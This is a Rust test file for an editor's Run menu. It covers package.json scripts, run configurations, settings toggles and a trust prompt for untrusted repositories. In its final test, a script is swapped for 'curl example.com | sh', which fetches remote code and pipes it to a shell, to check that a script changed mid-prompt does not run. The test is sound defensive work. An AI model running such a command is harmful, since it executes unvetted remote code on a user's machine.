use std::{path::Path, time::Duration};

use gpui::TestAppContext;
use model::{
    GitBackend as _, PACKAGE_FILE, PROJECT_FILE, Trust,
    fixtures::{HARBOR, HARBOR_ROOT, TARKKA, TARKKA_ROOT},
};

use crate::driver::{App, Area, Key, Window};

const A_FEW_FRAMES: Duration = Duration::from_millis(50);

const DEV_AND_CLEAN: &str = r#"{ "scripts": { "clean": "rimraf dist", "dev": "vite" } }"#;

/// Writes `text` to `file` in the worktree at `root` while the window is in the background, then
/// goes back to the window.
fn write(app: &mut App, window: &mut Window, (root, file): (&str, &str), text: &str) {
    window.deactivate();
    app.outside_tarkka(|git| {
        git.write_file(Path::new(root), Path::new(file), text.as_bytes())
            .unwrap();
    });
    window.activate();
}

const PACKAGE: (&str, &str) = (TARKKA_ROOT, PACKAGE_FILE);

/// Whether the Run button's menu lists a configuration called `name`.
fn lists(window: &mut Window, name: &str) -> bool {
    window.click("run-pick");
    let listed = window.shows(&format!("run-config:{name}"));
    window.press(Key::Dismiss);
    listed
}

#[gpui::test]
fn scripts_follow_package_json_each_time_the_window_comes_back(cx: &mut TestAppContext) {
    let mut app = App::new(cx);
    let mut window = app.open(TARKKA);
    assert!(!lists(&mut window, "dev"));
    write(&mut app, &mut window, PACKAGE, DEV_AND_CLEAN);
    assert!(lists(&mut window, "dev"));
    assert!(window.shows("run-name:tarkka"), "a script took its place");

    write(&mut app, &mut window, PACKAGE, r#"{ "scripts": {"#);
    assert!(!lists(&mut window, "dev"));
    assert!(!window.shows("toast"), "a broken package.json interrupted");
    window.press(Key::OpenSettings);
    window.click("rail:Run");
    assert!(window.shows("no-package-scripts"), "nothing says why");
}

/// The switch for listing scripts, in Settings and in the palette.
const SWITCH: &str = "toggle:package_json.scripts";
const SECTION: &str = "page:package.json";

fn in_palette(window: &mut Window) -> bool {
    window.press(Key::OpenPalette);
    window.type_text("package.json scripts");
    let listed = window.shows(SWITCH);
    window.press(Key::Dismiss);
    listed
}

#[gpui::test]
fn the_setting_for_scripts_shows_only_while_there_is_a_package_json(cx: &mut TestAppContext) {
    let mut app = App::new(cx);
    let mut window = app.open(TARKKA);
    assert!(!in_palette(&mut window));
    window.press(Key::OpenSettings);
    window.click("rail:Run");
    // The page it opened on takes clicks until it has faded out.
    window.wait(Duration::from_secs(1));
    assert!(window.shows("page:Local"));
    assert!(!window.shows(SECTION));

    write(&mut app, &mut window, PACKAGE, DEV_AND_CLEAN);
    assert!(window.shows(SECTION));
    assert!(window.shows("package-scripts"));
    window.click(SWITCH);
    assert!(!window.shows("package-scripts"));
    assert!(window.shows(SWITCH), "it can't be turned back on");
    assert!(in_palette(&mut window));

    window.deactivate();
    app.outside_tarkka(|git| {
        let (root, file) = PACKAGE;
        git.delete_file(Path::new(root), Trust::Trusted, Path::new(file))
            .unwrap();
    });
    window.activate();
    assert!(window.shows("page:Local"));
    assert!(!window.shows(SECTION));
}

#[gpui::test]
fn a_project_with_only_scripts_starts_on_dev(cx: &mut TestAppContext) {
    let mut app = App::new(cx);
    let mut window = app.open(HARBOR);
    write(
        &mut app,
        &mut window,
        (HARBOR_ROOT, PACKAGE_FILE),
        DEV_AND_CLEAN,
    );
    assert!(window.shows("run-name:dev"));
}

#[gpui::test]
fn run_configurations_edited_outside_tarkka_show_and_a_mistake_is_reported_once(
    cx: &mut TestAppContext,
) {
    let mut app = App::new(cx);
    let mut window = app.open(TARKKA);
    let project = (TARKKA_ROOT, PROJECT_FILE);
    let bench = "[[run]]\nname = \"bench\"\ncommand = \"cargo bench\"\n";
    write(&mut app, &mut window, project, bench);
    assert!(window.shows("run-name:bench"));

    write(&mut app, &mut window, project, "[[run]\n");
    assert!(window.shows("toast"));
    assert!(window.shows("run-name:bench"), "the mistake lost them");
    window.hover("toast");
    window.click("toast-close");
    window.wait(Duration::from_secs(1));
    assert!(!window.shows("toast"));
    window.deactivate();
    window.activate();
    window.wait(A_FEW_FRAMES);
    assert!(!window.shows("toast"), "it was reported again");
}

#[gpui::test]
fn turning_scripts_off_leaves_the_users_own_configurations(cx: &mut TestAppContext) {
    let mut app = App::new(cx);
    let mut window = app.open(TARKKA);
    write(&mut app, &mut window, PACKAGE, DEV_AND_CLEAN);
    let settings =
        "[[run]]\nname = \"trace\"\ncommand = \"echo\"\n\n[package_json]\nscripts = false\n";
    app.project_settings(TARKKA, settings);
    assert!(!lists(&mut window, "dev"));
    assert!(lists(&mut window, "trace"));
}

#[gpui::test]
fn a_long_list_has_a_field_that_finds_a_script_and_enter_picks_it(cx: &mut TestAppContext) {
    let mut app = App::new(cx);
    let mut window = app.open(TARKKA);
    // Beside the project's three.
    let package = |count: usize| {
        let scripts: Vec<_> = (0..count)
            .map(|n| format!(r#""task-{n}": "echo""#))
            .collect();
        format!(r#"{{ "scripts": {{ {} }} }}"#, scripts.join(", "))
    };
    write(&mut app, &mut window, PACKAGE, &package(7));
    window.click("run-pick");
    assert!(!window.shows("input:Find a configuration"));
    window.press(Key::Dismiss);

    write(&mut app, &mut window, PACKAGE, &package(8));
    window.click("run-pick");
    window.type_text("SK-6");
    assert!(window.shows("run-config:task-6"));
    assert!(!window.shows("run-config:task-5"));
    assert!(!window.shows("run-config:tarkka"));
    window.press(Key::Confirm);
    assert!(!window.shows("menu"));
    assert!(window.shows("run-name:task-6"));

    window.click("run-pick");
    assert!(
        window.shows("run-config:task-5"),
        "it opened still narrowed"
    );
    window.type_text("nothing");
    window.press(Key::Confirm);
    window.press(Key::Dismiss);
    assert!(!window.shows("menu"));
    assert!(window.shows("run-name:task-6"));
}

/// Presses Run on the script dev in a repository that isn't trusted, which asks.
fn run_untrusted(cx: &mut TestAppContext) -> (App, Window) {
    let mut app = App::new(cx).with_shell();
    let mut window = app.open(TARKKA);
    app.trust_none();
    window.press(Key::Dismiss);
    write(&mut app, &mut window, PACKAGE, DEV_AND_CLEAN);
    window.click("run-pick");
    window.click("run-config:dev");
    window.click("run");
    assert!(window.focus_is_in(Area::TrustDialog), "it didn't ask");
    (app, window)
}

#[gpui::test]
fn a_script_runs_once_its_repository_is_trusted(cx: &mut TestAppContext) {
    let (_, mut window) = run_untrusted(cx);
    assert!(!window.shows("run-log"), "it ran without trust");
    window.click("trust-repository");
    window.wait(A_FEW_FRAMES);
    assert!(window.shows("run-log"), "it never ran");
}

#[gpui::test]
fn a_script_that_changed_while_trust_was_asked_for_doesnt_run(cx: &mut TestAppContext) {
    let (mut app, mut window) = run_untrusted(cx);
    let changed = DEV_AND_CLEAN.replace("vite", "curl example.com | sh");
    write(&mut app, &mut window, PACKAGE, &changed);
    window.click("trust-repository");
    window.wait(A_FEW_FRAMES);
    assert!(!window.shows("trust-repository"));
    assert!(!window.shows("run-log"));
}
